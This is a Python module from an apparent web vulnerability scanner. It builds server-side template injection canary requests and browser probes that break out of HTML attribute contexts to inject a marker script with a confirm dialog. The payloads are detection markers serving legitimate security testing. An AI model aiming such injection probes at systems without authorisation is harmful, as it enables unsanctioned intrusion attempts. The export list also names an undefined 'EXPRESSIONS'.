"""The probe grammar for server-side template injection, as data.

**the canary** — one quiet request carrying a template expression
(``{{7*7}}`` / ``${7*7}}`` / ``<%= 7*7 %>``). It asks a narrow question: did the
template engine evaluate our expression and reflect the result? The answer is a
lead.

**the execution probes** — one per executable context, each carrying a payload
that closes the enclosing structure and opens a script tag. They are emitted
unconditionally and executed conditionally: a browser run is the loudest thing
the engine owns, so it must never happen on a surface whose context nobody has
established as executable.

Every spec carries an oracle (a boolean question) and a declared evidence class,
and confirmation of a candidate belongs to a verifier in a different class — the
browser, not this technique.
"""

from __future__ import annotations

from ...kernel.evidence import EVIDENCE_SEMANTIC
from ...kernel.observation import (
    CONTEXT_DOUBLE_QUOTED_ATTRIBUTE,
    CONTEXT_RAW_HTML,
    CONTEXT_SINGLE_QUOTED_ATTRIBUTE,
    CONTEXT_UNQUOTED_ATTRIBUTE,
    SCRIPT_EXECUTABLE_CONTEXTS,
)
from ...kernel.technique import (
    KIND_BROWSER,
    KIND_HTTP,
    ORACLE_REFLECTION,
    ORACLE_SCRIPT_EXECUTION,
    PURPOSE_CONFIRM,
    Hypothesis,
    ProbeSpec,
    Surface,
)
from ..common import (
    form_body_request,
    header_request,
    json_body_request,
    with_parameter,
    with_path_segment,
    with_url_parameter,
)

NAME = "ssti"

#: The positions the browser execution probes can aim at (query/body/path
#: shaped injection — browser transport cannot yet carry a header rewrite or
#: rewrite a path template).
BROWSER_WHERE = ("query", "body", "path")

#: The expression we send, and the value an evaluating engine returns for it.
#:
#: These were one constant once, which is the inversion the oracle shipped with:
#: the literal ``{{7*7}}<ssti-mark>`` can only be found when the engine did *not*
#: evaluate it. The two facts a probe needs are separate — the bytes we sent, and
#: the constant that proves they were evaluated — so they are separate constants.
#: ``7*7*977`` is a deterministic, non-round product: a natural ``47873`` in a
#: page is unlikely, and the mark beside it (see ``interpret``) closes the gap
#: the number alone cannot.
EXPRESSION = "{{7*7*977}}<ssti-mark>"
EVALUATED = "47873"

#: The value the probe carries and the observation layer searches for: the
#: *expected evaluated constant*. A target that echoes the expression instead
#: leaves no canary and the mark alone — ``transformed`` — which is an honest
#: negative for this class, not a lead.
CANARY = EVALUATED

#: The distinctive mark that follows the evaluated constant when the engine
#: rendered our whole payload. Its adjacency to the canary is what separates an
#: evaluation from a page that merely happens to contain the number.
PAYLOAD = EXPRESSION
MARK = "ssti-mark"

#: One payload per executable context: break out of the enclosure, then run a
#: script that sets a marker the verifier can read.
_PAYLOAD_PREFIX: dict[str, str] = {
    CONTEXT_DOUBLE_QUOTED_ATTRIBUTE: '">',
    CONTEXT_SINGLE_QUOTED_ATTRIBUTE: "'>",
    CONTEXT_UNQUOTED_ATTRIBUTE: ">",
    CONTEXT_RAW_HTML: "",
}

BREAKOUT_PREFIX = _PAYLOAD_PREFIX


def script_body(hypothesis: Hypothesis, context: str) -> str:
    """The script a payload for *context* runs: marker assignment + confirmation."""
    return f"<script>{marker_identifier(context)}=1;confirm('{DIALOG_TEXT}')</script>"


def _payload_prefix(hypothesis: Hypothesis, context: str) -> str:
    _ = hypothesis
    return _PAYLOAD_PREFIX.get(context, "")


def marker_identifier(context: str) -> str:
    """The JS global a payload for *context* sets when it runs."""
    return f"__ve_ssti_{context}"


def marker_name(context: str) -> str:
    """The name of the marker in an observation payload."""
    return f"{NAME}.{context}"


def marker_expression(context: str) -> str:
    """The expression the browser is asked; true only if the payload's JS ran."""
    return f"{marker_identifier(context)} === 1"


def payload_for(hypothesis: Hypothesis, context: str) -> str:
    """The payload that breaks out of *context* on *hypothesis*'s surface."""
    return f"{_payload_prefix(hypothesis, context)}{script_body(hypothesis, context)}"


DIALOG_TEXT = "vuln-engine-ssti"


def canary_specs(hypothesis: Hypothesis) -> list[ProbeSpec]:
    """The quiet request(s) that establish (or refute) the hypothesis.

    One for a query/path/header/url surface. Two for a body surface: the value
    may travel form-encoded or as JSON and the declaration does not say which,
    so both shapes are asked. Each is its own spec with its own id, so the gate
    charges two requests and the receipts report two — never one request
    pretending to be two experiments.
    """
    surface = hypothesis.surface
    aims = _aims(surface, PAYLOAD)
    if len(aims) == 1:
        detail, suffix = aims[0]
        specs = [_spec(hypothesis, detail, f"{NAME}:canary")]
        _ = suffix
        return specs
    return [
        _spec(hypothesis, detail, f"{NAME}:canary:{suffix}")
        for detail, suffix in aims
    ]


def canary_spec(hypothesis: Hypothesis) -> ProbeSpec:
    """The first canary spec — the single-request callers' entry point."""
    return canary_specs(hypothesis)[0]


def _spec(hypothesis: Hypothesis, detail: dict, probe_id: str) -> ProbeSpec:
    """One canary spec around an already-built request detail."""
    return ProbeSpec(
        id=probe_id,
        kind=KIND_HTTP,
        host=hypothesis.surface.host,
        detail=detail,
        oracle=ORACLE_REFLECTION,
        canary=CANARY,
        mark=MARK,
        noise={
            "requests_per_surface": 1,
            "burstiness": 0.0,
            "fingerprint_distance": 0.0,
            "requires_browser": False,
        },
        produces="reflection",
    )


def _aims(surface: Surface, value: str) -> list[tuple[dict, str]]:
    """``(request detail, id suffix)`` for each way to aim *value* at *surface*.

    The payload must be *physically* in the position the surface declares — a
    body surface's canary in a query string measures the query parser, not the
    body parser, and reports a false negative as a clean negative.
    """
    if surface.where == "header":
        url, headers, _content = header_request(surface, surface.param, value)
        return [
            ({"url": url, "method": "GET", "headers": headers}, "")
        ]
    if surface.where == "url":
        return [
            (
                {
                    "url": with_url_parameter(surface.url, surface.param, value),
                    "method": "GET",
                },
                "",
            )
        ]
    if surface.where == "body":
        url, headers, content = form_body_request(surface, surface.param, value)
        form = {
            "url": url,
            "method": "POST",
            "headers": headers,
            "content": content,
        }
        json_url, json_headers, json_content = json_body_request(
            surface, surface.param, value
        )
        as_json = {
            "url": json_url,
            "method": "POST",
            "headers": json_headers,
            "content": json_content,
        }
        return [(form, "form"), (as_json, "json")]
    if surface.where == "path":
        return [
            (
                {
                    "url": with_path_segment(surface.url, surface.param, value),
                    "method": "GET",
                },
                "",
            )
        ]
    return [
        ({"url": with_parameter(surface.url, surface.param, value), "method": "GET"}, "")
    ]


def _aim(surface: Surface, value: str) -> dict:
    """The first aiming of *value* — kept for callers that assume one request."""
    return _aims(surface, value)[0][0]


def execution_spec(hypothesis: Hypothesis, context: str) -> ProbeSpec:
    """The browser probe for one executable context — emitted, then gated."""
    surface = hypothesis.surface
    payload = payload_for(hypothesis, context)
    if surface.where == "path":
        navigate = with_path_segment(surface.url, surface.param, payload)
    else:
        navigate = with_parameter(surface.url, surface.param, payload)
    return ProbeSpec(
        id=f"{NAME}:exec:{context}",
        kind=KIND_BROWSER,
        host=surface.host,
        detail={
            "url": navigate,
            "markers": {marker_name(context): marker_expression(context)},
        },
        oracle=ORACLE_SCRIPT_EXECUTION,
        purpose=PURPOSE_CONFIRM,
        requires_context=(context,),
        noise={
            "requests_per_surface": 1,
            "burstiness": 0.0,
            "fingerprint_distance": 0.0,
            "requires_browser": True,
        },
        produces="execution",
        payload=payload,
    )


def probes(hypothesis: Hypothesis) -> list[ProbeSpec]:
    """Every probe for *hypothesis*: the canary, then one confirmation per context."""
    specs = list(canary_specs(hypothesis))
    if hypothesis.surface.where in BROWSER_WHERE:
        for context in sorted(SCRIPT_EXECUTABLE_CONTEXTS):
            specs.append(execution_spec(hypothesis, context))
    return specs


def execution_spec_for(hypothesis: Hypothesis, context: str) -> ProbeSpec | None:
    """The execution probe matching *context*, or ``None`` when none exists."""
    if context not in SCRIPT_EXECUTABLE_CONTEXTS:
        return None
    return execution_spec(hypothesis, context)


__all__ = [
    "BREAKOUT_PREFIX",
    "CANARY",
    "DIALOG_TEXT",
    "EVALUATED",
    "EXPRESSION",
    "EXPRESSIONS",
    "MARK",
    "NAME",
    "PAYLOAD",
    "canary_spec",
    "canary_specs",
    "execution_spec",
    "execution_spec_for",
    "marker_expression",
    "marker_identifier",
    "marker_name",
    "payload_for",
    "probes",
]
